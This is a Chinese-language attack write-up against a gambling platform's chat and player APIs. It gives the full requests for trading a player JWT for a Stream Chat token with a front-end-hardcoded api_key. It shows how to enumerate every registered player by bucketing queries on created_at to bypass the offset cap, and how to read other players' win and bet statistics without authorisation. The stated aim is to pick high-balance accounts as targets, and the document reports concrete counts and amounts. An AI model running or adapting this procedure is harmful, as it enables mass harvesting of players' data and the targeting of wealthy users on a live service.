# thrill1111 Stream Chat QueryUsers 全量玩家池枚举（offset≤1000 用 created_at 时间分桶绕过）+ 他人玩家 profile 盈亏统计低权越权读

## 前置条件
1. 任意有效玩家 JWT（自建号即可）。
2. chrome131 TLS 指纹 + thrill-visitor-id cookie（api.thrill1111.com 侧需要）；chat.stream-io-api.com 本身无挑战。
3. Stream app api_key=4d8wr6n7rwmy（前端 bundle 硬编码，见 KB「thrill1111 聊天子系统 Stream api_key 前端硬编码…」）。

## 步骤 1：玩家 JWT 换 Stream user token
POST https://api.thrill1111.com/chat/v1/chat/token HTTP/1.1
Host: api.thrill1111.com
Authorization: Bearer <player JWT>
content-type: application/json
→ 200 {"jwt":"<Stream HS256 user token>"}，解码 payload：user_id = 本人 publicId、iss="Stream Chat Java SDK"。

## 步骤 2：QueryUsers 基础枚举（未禁用，低权 token 可任意过滤）
GET https://chat.stream-io-api.com/users?api_key=4d8wr6n7rwmy&payload=<URL编码 JSON> HTTP/1.1
Authorization: <Stream JWT>
stream-auth-type: jwt

payload 基础形：
{"filter_conditions":{"role":{"$eq":"user"},"banned":{"$eq":false}},"sort":[{"field":"created_at","direction":-1}],"limit":100,"offset":0}
→ 200 {"users":[...x100]}，字段：id(=玩家 publicId)/name/role/banned/online/created_at/updated_at/last_active/vipTierCode/vipTierName。

## 步骤 3：绕 offset≤1000 硬限（created_at 时间分桶）
单查询 offset>1000 → 400 {"code":4,"message":"QueryUsers failed with error: \"offset must be 1,000 or less\""}。

绕过算法（伪码）：
```
cursor = 当前时间 ISO8601
while True:
    filter_conditions.created_at = {"$lt": cursor}   # 其余条件同上
    循环翻页：offset 0,100,...,900（每桶最多 1099 条）
    if 本桶返回 < 1000: break   # 到底
    cursor = 本桶最老一条的 created_at
```
实测 9 个时间桶（覆盖 2025-12-05 ~ 2026-11-14 全注册时段）共 9457 名 role=user banned=false 真实玩家；尾桶 805<1099 即枯竭。VIP 分布：Base 8481 / Bronze 311 / Silver 103 / Gold 148 / Platinum 240 / Emerald 76 / Diamond 5；5058 带 username，109 实时在线。
名册字段对接：QueryUsers 的 username ↔ profile 接口路径键；id = publicId。

## 步骤 4：他人 profile 盈亏统计越权读（第二观察面，找高余额目标）
GET https://api.thrill1111.com/player-game-activity/v1/players/<他人username>/profile HTTP/1.1
Host: api.thrill1111.com
Authorization: Bearer <自己的玩家 JWT>
accept: application/json
→ 200：allTops/casinoTops 的 biggestBets/biggestWins/luckiest —— 金额、币种、gameCode、multiplier、投注 publicId、roundCreatedAt、joinedAt、hideStats。
样本：allTops.biggestWins[0]={"amount":{"currency":"USDT","value":"29384.343900192771384274"},"multiplier":"4144.6","gameCode":"pgpzeusvshadesgodsofwar250","roundCreatedAt":"2026-11-09T15:36:41Z"}；biggestBets[0] 1440 USDT thrill-blackjack。盈亏量级直接暴露有余额账号，供后续目标筛选。

判据细节：
- 14 样本 8×200、6×404 player_profile_not_found（未建 profile 的玩家 404，非鉴权拒绝；兼作 username-profile 存在性 oracle）。
- 对照：同 Bearer 打无 profile 的自己 → 404 player_profile_not_found（正常）。
- 关联面阴性：GET /referral/v1/referral-links?username=<他人> → 200 {"items":[],"totalCount":0}（self-scope）。

## 失败常见原因
- api.thrill1111.com 403 request_denied：没带 chrome131 指纹/主站 visitor cookie；chat.stream-io-api.com 无此问题。
- 400 "offset must be 1,000 or less"：忘加 created_at 时间桶，或单桶 offset 走超 1000。
- profile 404 player_profile_not_found：不是鉴权拒绝，换样本即可。
- Stream token 401：token 只绑定换发时的 publicId，重换即可。

## 证伪条件
若 offset>1000 不再报 400（平台放开分页），分桶结论作废；若 profile 带/不带 Bearer 响应无差异，则「低权越权读」降级为公开接口。